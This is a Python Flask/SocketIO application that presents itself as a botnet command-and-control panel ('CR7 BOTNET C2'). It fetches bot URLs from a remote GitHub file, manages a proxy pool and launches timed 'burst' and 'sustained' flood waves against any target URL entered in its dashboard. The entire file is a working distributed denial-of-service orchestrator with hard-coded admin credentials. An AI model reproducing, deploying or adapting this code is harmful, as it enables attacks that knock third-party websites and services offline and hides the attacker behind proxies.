import asyncio
import aiohttp
import httpx
import sqlite3
import time
import threading
import secrets
from functools import wraps
from flask import Flask, render_template_string, request, session, redirect, url_for
from flask_socketio import SocketIO, emit
from datetime import datetime, timedelta

# --- CONFIGURATION ---
GITHUB_BOT_URL = "https://raw.githubusercontent.com/nkarthikraja-32/bot/main/bots.txt"
PORT = 80
MAX_CONCURRENT = 1000          # max simultaneous outbound requests – safe for 1 GB RAM
AUTH_USERNAME = "admin"
AUTH_PASSWORD = "karthikraja2007"

# --- GLOBAL PROXY STORAGE (loaded from DB) ---
PROXY_LIST = []  # list of "http://ip:port" or "http://user:pass@ip:port"

app = Flask(__name__)
app.config['SECRET_KEY'] = secrets.token_hex(32)
app.config['PERMANENT_SESSION_LIFETIME'] = timedelta(hours=1)
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='threading')

# --- GLOBAL STATE ---
BOT_ARMY = []
active_attacks = {}
attack_counter = 0

def init_db():
    with sqlite3.connect('cr7_botnet.db') as conn:
        # Attack history table
        conn.execute('''CREATE TABLE IF NOT EXISTS attack_history
                      (id INTEGER PRIMARY KEY AUTOINCREMENT,
                       target TEXT, duration INTEGER, method TEXT,
                       timestamp TEXT, success_rate TEXT, nodes_used INTEGER)''')
        # Proxies table
        conn.execute('''CREATE TABLE IF NOT EXISTS proxies
                      (id INTEGER PRIMARY KEY AUTOINCREMENT,
                       proxy_raw TEXT UNIQUE)''')
init_db()

def load_proxies_from_db():
    """Load proxies from database into global PROXY_LIST."""
    global PROXY_LIST
    with sqlite3.connect('cr7_botnet.db') as conn:
        rows = conn.execute("SELECT proxy_raw FROM proxies").fetchall()
        PROXY_LIST = []
        for (raw,) in rows:
            parsed = parse_proxy(raw)
            if parsed:
                PROXY_LIST.append(parsed)
    return len(PROXY_LIST)

def parse_proxy(raw):
    """
    Convert raw proxy string to aiohttp-compatible proxy URL.
    Supports:
      - ip:port                      -> http://ip:port
      - ip:port:user:pass            -> http://user:pass@ip:port
      - http://ip:port               -> http://ip:port (returned as-is)
      - http://user:pass@ip:port     -> returned as-is
    Returns None if invalid.
    """
    raw = raw.strip()
    if not raw:
        return None
    # Already a full URL? Return if it starts with http://
    if raw.startswith("http://") or raw.startswith("https://"):
        return raw
    parts = raw.split(":")
    if len(parts) == 2:
        # ip:port
        ip, port = parts
        return f"http://{ip}:{port}"
    elif len(parts) == 4:
        # ip:port:user:pass
        ip, port, user, pwd = parts
        return f"http://{user}:{pwd}@{ip}:{port}"
    else:
        return None

def sync_bot_army():
    global BOT_ARMY
    try:
        r = httpx.get(GITHUB_BOT_URL, timeout=10)
        r.raise_for_status()
        BOT_ARMY = [line.strip() for line in r.text.splitlines() if line.strip().startswith("http")]
        return len(BOT_ARMY)
    except Exception as e:
        print(f"Bot Army Sync Error: {e}")
        return 0

def require_auth(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get('authenticated'):
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated

# --- ASYNC ATTACK HELPERS ---
async def hit_target(session, url, target, duration, proxy):
    params = {"url": target, "duration": duration}
    try:
        async with session.get(url, params=params, proxy=proxy, timeout=5) as resp:
            return resp.status < 400
    except:
        return False

async def attack_wave(session, bots, target, duration, proxies, sem):
    """Send command to all bots with proxy rotation, respecting semaphore."""
    tasks = []
    for i, bot_url in enumerate(bots):
        proxy = proxies[i % len(proxies)] if proxies else None
        async def _task(bot_url=bot_url, proxy=proxy):
            async with sem:
                return await hit_target(session, bot_url, target, duration, proxy)
        tasks.append(_task())
    results = await asyncio.gather(*tasks)
    return sum(1 for r in results if r)

# --- ATTACK ENGINES (completely asyncio) ---
async def execute_attack(target, duration, method):
    global attack_counter
    if not BOT_ARMY:
        socketio.emit('log', {'m': "⚠️ ERROR: Bot army is empty. Syncing nodes..."})
        if sync_bot_army() == 0:
            socketio.emit('log', {'m': "💀 CRITICAL: Could not fetch bots from GitHub."})
            return

    # Take a snapshot of the current proxy list to avoid mid-attack mutations
    proxies_snapshot = list(PROXY_LIST) if PROXY_LIST else [None]
    attack_counter += 1
    attack_id = attack_counter
    stop_event = threading.Event()
    active_attacks[attack_id] = {
        'event': stop_event,
        'info': {
            'id': attack_id,
            'target': target,
            'duration': duration,
            'method': method,
            'start_time': datetime.now().strftime("%H:%M:%S"),
            'status': 'running'
        }
    }
    socketio.emit('active_attacks_update', get_active_attacks_list())
    socketio.emit('log', {'m': f"⚔️ CR7 ATTACK #{attack_id}: {target} | {method.upper()} | {duration}s | Bots: {len(BOT_ARMY)} | Proxies: {len(proxies_snapshot)}"})

    connector = aiohttp.TCPConnector(limit=MAX_CONCURRENT, force_close=True)
    timeout = aiohttp.ClientTimeout(total=8, connect=3)
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        try:
            if method == "burst":
                await execute_burst_attack(session, sem, target, duration, stop_event, proxies_snapshot)
            elif method == "sustained":
                await execute_sustained_wave(session, sem, target, duration, stop_event, proxies_snapshot)
        finally:
            if attack_id in active_attacks:
                active_attacks[attack_id]['info']['status'] = 'finished'
                socketio.emit('active_attacks_update', get_active_attacks_list())
                del active_attacks[attack_id]
                socketio.emit('active_attacks_update', get_active_attacks_list())

def get_active_attacks_list():
    return [v['info'] for v in active_attacks.values()]

async def execute_burst_attack(session, sem, target, duration, stop_event, proxies):
    start_ts = time.time()
    burst_count = 0
    total_success = 0

    while time.time() - start_ts < duration and not stop_event.is_set():
        burst_count += 1
        remaining = int(duration - (time.time() - start_ts))
        socketio.emit('log', {'m': f"💥 BURST #{burst_count} launched | Time remaining: {remaining}s"})

        burst_success = await attack_wave(session, BOT_ARMY, target, min(8, remaining), proxies, sem)
        total_success += burst_success
        socketio.emit('log', {'m': f"✅ BURST #{burst_count} complete: {burst_success}/{len(BOT_ARMY)} bots hit"})

        if time.time() - start_ts < duration:
            for _ in range(8):
                if stop_event.is_set():
                    break
                await asyncio.sleep(1)

    exec_time = round(time.time() - start_ts, 2)
    with sqlite3.connect('cr7_botnet.db') as conn:
        conn.execute("INSERT INTO attack_history (target, duration, method, timestamp, success_rate, nodes_used) VALUES (?,?,?,?,?,?)",
                     (target, duration, "burst", datetime.now().strftime("%H:%M:%S"),
                      f"{total_success}/{len(BOT_ARMY) * burst_count}", len(BOT_ARMY)))
        conn.commit()
    if not stop_event.is_set():
        socketio.emit('log', {'m': f"🏆 BURST CAMPAIGN COMPLETE: {burst_count} bursts | Total hits: {total_success} | Time: {exec_time}s"})
    socketio.emit('update_ui', {'count': len(BOT_ARMY)})

async def execute_sustained_wave(session, sem, target, duration, stop_event, proxies):
    start_ts = time.time()
    wave_count = 0
    total_success = 0

    while time.time() - start_ts < duration and not stop_event.is_set():
        wave_count += 1
        remaining = int(duration - (time.time() - start_ts))
        socketio.emit('log', {'m': f"🌊 WAVE #{wave_count} launched | Time remaining: {remaining}s"})

        wave_success = await attack_wave(session, BOT_ARMY, target, min(5, remaining), proxies, sem)
        total_success += wave_success
        socketio.emit('log', {'m': f"✅ WAVE #{wave_count} done: {wave_success}/{len(BOT_ARMY)} hits"})

        if time.time() - start_ts < duration:
            for _ in range(5):
                if stop_event.is_set():
                    break
                await asyncio.sleep(1)

    exec_time = round(time.time() - start_ts, 2)
    with sqlite3.connect('cr7_botnet.db') as conn:
        conn.execute("INSERT INTO attack_history (target, duration, method, timestamp, success_rate, nodes_used) VALUES (?,?,?,?,?,?)",
                     (target, duration, "sustained", datetime.now().strftime("%H:%M:%S"),
                      f"{total_success}/{len(BOT_ARMY) * wave_count}", len(BOT_ARMY)))
        conn.commit()
    if not stop_event.is_set():
        socketio.emit('log', {'m': f"🌊 SUSTAINED WAVE COMPLETE: {wave_count} waves | Total hits: {total_success} | Time: {exec_time}s"})
    socketio.emit('update_ui', {'count': len(BOT_ARMY)})

# --- UI & ROUTES ---
LOGIN_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>SPECIAL BOTNET // ACCESS</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
        body { background: #0a0000; color: #ff3333; font-family: 'Share Tech Mono', monospace; }
        .glow-text { text-shadow: 0 0 20px #ff3333; }
        .input-dark { background: #111; border: 1px solid #ff3333; padding: 12px; color: #ff3333; outline: none; }
        .input-dark:focus { border-color: #fff; }
        .btn-auth { background: #ff3333; color: #000; font-weight: bold; padding: 12px; width: 100%; border: none; cursor: pointer; }
        .btn-auth:hover { background: #fff; }
    </style>
</head>
<body class="flex items-center justify-center min-h-screen">
    <div class="bg-black border border-red-500 p-8 w-96">
        <h1 class="text-3xl font-bold text-center mb-6 glow-text">CR7 BOTNET</h1>
        <p class="text-xs text-center text-red-700 mb-6">[ COMMAND AUTH ]</p>
        <form method="POST" action="/login" class="space-y-4">
            <input type="text" name="username" placeholder="Username" class="input-dark">
            <input type="password" name="password" placeholder="Password" class="input-dark">
            <button type="submit" class="btn-auth">AUTHENTICATE</button>
        </form>
        {% if error %}
        <p class="text-red-500 text-xs mt-4 text-center">{{ error }}</p>
        {% endif %}
    </div>
</body>
</html>
"""

DASHBOARD_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>CR7 BOTNET // COMMAND CENTER</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/socket.io/4.0.1/socket.io.js"></script>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
        body { background: #0a0000; color: #ff3333; font-family: 'Share Tech Mono', monospace; }
        .glow-text { text-shadow: 0 0 10px #ff3333; }
        .log-stream { background: #000; border: 1px solid #ff3333; height: 400px; overflow-y: auto; padding: 20px; font-size: 12px; }
        .input-dark { background: #111; border: 1px solid #ff3333; padding: 10px; color: #ff3333; outline: none; }
        .input-dark:focus { border-color: #fff; }
        .btn-attack { background: #ff3333; color: #000; font-weight: bold; text-transform: uppercase; letter-spacing: 1px; padding: 12px; border: none; cursor: pointer; }
        .btn-attack:hover { background: #fff; box-shadow: 0 0 20px #ff3333; }
        .btn-stop { background: #fff; color: #ff3333; font-weight: bold; text-transform: uppercase; letter-spacing: 1px; padding: 6px 12px; border: 1px solid #ff3333; cursor: pointer; }
        .btn-stop:hover { background: #ff3333; color: #000; }
        .btn-sync { background: #111; border: 1px solid #ff3333; color: #ff3333; padding: 6px 12px; cursor: pointer; }
        .btn-sync:hover { background: #ff3333; color: #000; }
        .btn-proxy { background: #111; border: 1px solid #ff3333; color: #ff3333; padding: 6px 12px; cursor: pointer; }
        .btn-proxy:hover { background: #ff3333; color: #000; }
        .pulse { animation: pulse 2s infinite; }
        @keyframes pulse { 0% { opacity: 1; } 50% { opacity: 0.3; } 100% { opacity: 1; } }
        .loading-spinner { border: 2px solid #ff3333; border-top: 2px solid #000; border-radius: 50%; width: 14px; height: 14px; animation: spin 1s linear infinite; display: inline-block; margin-left: 5px; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
</head>
<body class="p-8">
    <div class="max-w-6xl mx-auto">
        <header class="flex justify-between items-center mb-12 border-b border-red-700 pb-6">
            <div>
                <h1 class="text-4xl font-black glow-text">CR7 <span class="text-white">BOTNET C2</span></h1>
                <p class="text-xs text-red-700 uppercase tracking-widest">Distributed Attack Orchestrator</p>
            </div>
            <div class="text-right">
                <p class="text-xs text-red-700 uppercase">Botnet Status</p>
                <div class="flex items-center gap-3 justify-end">
                    <span class="text-red-500 font-bold text-2xl pulse" id="node-count">0</span>
                    <button onclick="sync()" class="btn-sync" id="sync-btn">SYNC</button>
                    <a href="/logout" class="text-xs text-white hover:text-red-300 border border-red-500 px-2 py-1">LOGOUT</a>
                </div>
                <div id="sync-loader" class="hidden text-red-500 text-xs mt-1">Syncing...</div>
            </div>
        </header>

        <div class="grid grid-cols-12 gap-8">
            <div class="col-span-4 space-y-6">
                <div class="border border-red-700 p-6">
                    <h2 class="text-xs text-red-500 uppercase mb-6 tracking-widest">Mission Config</h2>
                    <div class="space-y-5">
                        <div class="flex flex-col">
                            <label class="text-xs text-red-700 mb-2 uppercase">Target URL</label>
                            <input type="text" id="target" class="input-dark" placeholder="https://target.com">
                        </div>
                        <div class="flex flex-col">
                            <label class="text-xs text-red-700 mb-2 uppercase">Duration (seconds)</label>
                            <input type="number" id="duration" class="input-dark" value="60">
                        </div>
                        <div class="flex flex-col">
                            <label class="text-xs text-red-700 mb-2 uppercase">Attack Method</label>
                            <select id="method" class="input-dark">
                                <option value="sustained">Sustained Wave (5s cycle)</option>
                                <option value="burst">Burst Attack (8s cycle)</option>
                            </select>
                        </div>
                        <button onclick="launch()" class="btn-attack w-full">⚡ EXECUTE ATTACK</button>
                    </div>
                </div>

                <!-- PROXY MANAGEMENT PANEL -->
                <div class="border border-red-700 p-6">
                    <h2 class="text-xs text-red-500 uppercase mb-4 tracking-widest">Proxy Manager</h2>
                    <div class="flex gap-2 items-center mb-3">
                        <span class="text-xs text-red-700">Active Proxies:</span>
                        <span id="proxy-count" class="text-red-400 font-bold text-sm">0</span>
                    </div>
                    <textarea id="proxy-input" class="input-dark w-full h-24 text-xs" placeholder="ip:port&#10;or ip:port:user:pass&#10;one per line"></textarea>
                    <div class="flex gap-2 mt-3">
                        <button onclick="addProxies()" class="btn-proxy flex-1">ADD PROXIES</button>
                        <button onclick="clearProxies()" class="btn-proxy flex-1 text-red-600 border-red-600">CLEAR ALL</button>
                    </div>
                    <div class="mt-4 max-h-48 overflow-y-auto border border-red-900 p-2">
                        <div id="proxy-list" class="text-xs text-red-500 space-y-1">
                            <span class="text-red-700">No proxies loaded.</span>
                        </div>
                    </div>
                </div>

                <div class="border border-red-700 p-4 text-xs text-red-700">
                    <p>MODE: <span class="text-red-500">MULTI-THREADED</span></p>
                    <p>THREADS: <span class="text-red-500">200 CONCURRENT</span></p>
                    <p>METHODS: <span class="text-red-500">BURST + SUSTAINED</span></p>
                    <p>RAM: 1.0GB (OPTIMIZED)</p>
                </div>
            </div>

            <div class="col-span-8 space-y-6">
                <!-- Active Attacks Panel -->
                <div class="border border-red-700 p-4">
                    <h2 class="text-xs text-red-500 uppercase mb-2 tracking-widest">Active Attacks</h2>
                    <div id="active-attacks" class="text-xs space-y-1">
                        <span class="text-red-700">No active attacks.</span>
                    </div>
                </div>

                <div class="log-stream" id="logs">
                    <div class="text-red-700">[CR7] Botnet matrix initialized. Awaiting command.</div>
                </div>
                <div class="border border-red-700 p-4">
                    <h2 class="text-xs text-red-500 uppercase mb-2 tracking-widest">Mission History</h2>
                    <div id="history-list" class="space-y-2 text-xs"></div>
                </div>
            </div>
        </div>
    </div>

    <script>
        const socket = io();

        function sync() {
            document.getElementById('sync-btn').disabled = true;
            document.getElementById('sync-loader').classList.remove('hidden');
            socket.emit('manual_sync');
        }

        function launch() {
            const t = document.getElementById('target').value;
            const d = document.getElementById('duration').value;
            const m = document.getElementById('method').value;
            if(!t) return alert("Target required.");
            socket.emit('start_attack', {target: t, duration: d, method: m});
        }

        function stopAttack(attackId) {
            socket.emit('stop_attack', {attack_id: attackId});
        }

        // Proxy management functions
        function addProxies() {
            const raw = document.getElementById('proxy-input').value.trim();
            if (!raw) return alert("Paste proxy list first.");
            const lines = raw.split('\\n').filter(l => l.trim() !== '');
            socket.emit('add_proxies', { proxies: lines });
        }

        function clearProxies() {
            if (confirm("Remove ALL proxies?")) {
                socket.emit('clear_proxies');
            }
        }

        function deleteProxy(proxyId) {
            socket.emit('delete_proxy', { proxy_id: proxyId });
        }

        // Listeners
        socket.on('log', (data) => {
            const l = document.getElementById('logs');
            const d = document.createElement('div');
            d.className = "mb-1";
            d.innerHTML = `<span class="text-red-800">[${new Date().toLocaleTimeString()}]</span> <span class="${data.m.includes('ERROR') || data.m.includes('CRITICAL') ? 'text-white' : data.m.includes('STOPPED') ? 'text-yellow-400' : 'text-red-400'}">${data.m}</span>`;
            l.appendChild(d);
            l.scrollTop = l.scrollHeight;
        });

        socket.on('update_ui', (data) => {
            document.getElementById('node-count').innerText = data.count;
            document.getElementById('sync-btn').disabled = false;
            document.getElementById('sync-loader').classList.add('hidden');
            fetch('/get_history').then(r => r.json()).then(items => {
                document.getElementById('history-list').innerHTML = items.map(i => `
                    <div class="flex justify-between border-b border-red-900 py-1">
                        <span class="text-red-400 w-1/4 truncate">${i[1]}</span>
                        <span class="text-red-500 w-1/4">${i[3].toUpperCase()}</span>
                        <span class="text-red-300">${i[5]} SUCCESS</span>
                        <span class="text-red-700">${i[4]}</span>
                    </div>
                `).join('');
            });
        });

        socket.on('active_attacks_update', (attacks) => {
            const container = document.getElementById('active-attacks');
            if (!attacks || attacks.length === 0) {
                container.innerHTML = '<span class="text-red-700">No active attacks.</span>';
                return;
            }
            container.innerHTML = attacks.map(a => `
                <div class="flex justify-between items-center border-b border-red-900 py-1">
                    <span class="text-red-400">#${a.id}</span>
                    <span class="text-red-500">${a.target}</span>
                    <span class="text-red-600">${a.method}</span>
                    <span class="text-red-700">${a.start_time}</span>
                    <span class="text-yellow-400">${a.status}</span>
                    ${a.status === 'running' ? `<button onclick="stopAttack(${a.id})" class="btn-stop text-xs">STOP</button>` : ''}
                </div>
            `).join('');
        });

        // Proxy list update
        socket.on('proxy_list_update', (data) => {
            const listEl = document.getElementById('proxy-list');
            const countEl = document.getElementById('proxy-count');
            countEl.innerText = data.count;
            if (data.proxies.length === 0) {
                listEl.innerHTML = '<span class="text-red-700">No proxies loaded.</span>';
                return;
            }
            listEl.innerHTML = data.proxies.map(p => `
                <div class="flex justify-between items-center border-b border-red-900 py-0.5">
                    <span class="text-red-400 truncate">${p.raw}</span>
                    <button onclick="deleteProxy(${p.id})" class="text-xs text-red-600 hover:text-white ml-2">✕</button>
                </div>
            `).join('');
        });

        // Initial sync + proxy load
        window.onload = () => { 
            sync(); 
            socket.emit('get_proxies');
        };
    </script>
</body>
</html>
"""

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        if username == AUTH_USERNAME and password == AUTH_PASSWORD:
            session['authenticated'] = True
            session['login_time'] = datetime.now().isoformat()
            return redirect(url_for('index'))
        else:
            return render_template_string(LOGIN_HTML, error="Invalid credentials")
    return render_template_string(LOGIN_HTML)

@app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('login'))

@app.route('/')
@require_auth
def index():
    return render_template_string(DASHBOARD_HTML)

@app.route('/get_history')
@require_auth
def get_history():
    with sqlite3.connect('cr7_botnet.db') as conn:
        data = conn.execute("SELECT * FROM attack_history ORDER BY id DESC LIMIT 5").fetchall()
        return [list(row) for row in data]

# --- SOCKET EVENTS ---

@socketio.on('manual_sync')
def handle_sync():
    count = sync_bot_army()
    emit('log', {'m': f"Bot army synced: {count} nodes ready for deployment."})
    emit('update_ui', {'count': count})

@socketio.on('start_attack')
def handle_attack(data):
    target = data.get('target')
    duration = int(data.get('duration', 60))
    method = data.get('method', 'sustained')
    threading.Thread(target=lambda: asyncio.run(execute_attack(target, duration, method))).start()

@socketio.on('stop_attack')
def handle_stop_attack(data):
    attack_id = data.get('attack_id')
    if attack_id and attack_id in active_attacks:
        active_attacks[attack_id]['event'].set()
        emit('log', {'m': f"🛑 Stop signal sent for attack #{attack_id}."})
    else:
        emit('log', {'m': f"⚠️ Attack #{attack_id} not found or already finished."})

# --- PROXY MANAGEMENT SOCKET EVENTS ---

def send_proxy_list():
    """Broadcast current proxy list to all clients."""
    with sqlite3.connect('cr7_botnet.db') as conn:
        rows = conn.execute("SELECT id, proxy_raw FROM proxies ORDER BY id").fetchall()
        proxies = [{'id': row[0], 'raw': row[1]} for row in rows]
    socketio.emit('proxy_list_update', {'count': len(proxies), 'proxies': proxies})

@socketio.on('get_proxies')
def handle_get_proxies():
    send_proxy_list()

@socketio.on('add_proxies')
def handle_add_proxies(data):
    new_proxies = data.get('proxies', [])
    if not isinstance(new_proxies, list):
        return
    added = 0
    errors = []
    with sqlite3.connect('cr7_botnet.db') as conn:
        current_count = conn.execute("SELECT COUNT(*) FROM proxies").fetchone()[0]
        for raw in new_proxies:
            raw = raw.strip()
            if not raw:
                continue
            if parse_proxy(raw) is None:
                errors.append(f"Invalid format: {raw}")
                continue
            if current_count + added >= 1000:
                emit('log', {'m': "⚠️ Maximum 1000 proxies reached."})
                break
            try:
                conn.execute("INSERT OR IGNORE INTO proxies (proxy_raw) VALUES (?)", (raw,))
                added += 1
            except sqlite3.IntegrityError:
                errors.append(f"Duplicate: {raw}")
        conn.commit()
    # Reload global PROXY_LIST
    load_proxies_from_db()
    emit('log', {'m': f"✅ Added {added} proxies. Total: {load_proxies_from_db()}. Errors: {len(errors)}"})
    send_proxy_list()

@socketio.on('delete_proxy')
def handle_delete_proxy(data):
    proxy_id = data.get('proxy_id')
    if proxy_id:
        with sqlite3.connect('cr7_botnet.db') as conn:
            conn.execute("DELETE FROM proxies WHERE id=?", (proxy_id,))
            conn.commit()
        load_proxies_from_db()
        emit('log', {'m': f"🗑 Proxy #{proxy_id} removed."})
        send_proxy_list()

@socketio.on('clear_proxies')
def handle_clear_proxies():
    with sqlite3.connect('cr7_botnet.db') as conn:
        conn.execute("DELETE FROM proxies")
        conn.commit()
    load_proxies_from_db()
    emit('log', {'m': "🧹 All proxies cleared."})
    send_proxy_list()

if __name__ == '__main__':
    # Initialize DB and load proxies on startup
    load_proxies_from_db()
    sync_bot_army()
    socketio.run(app, host="0.0.0.0", port=PORT, allow_unsafe_werkzeug=True)
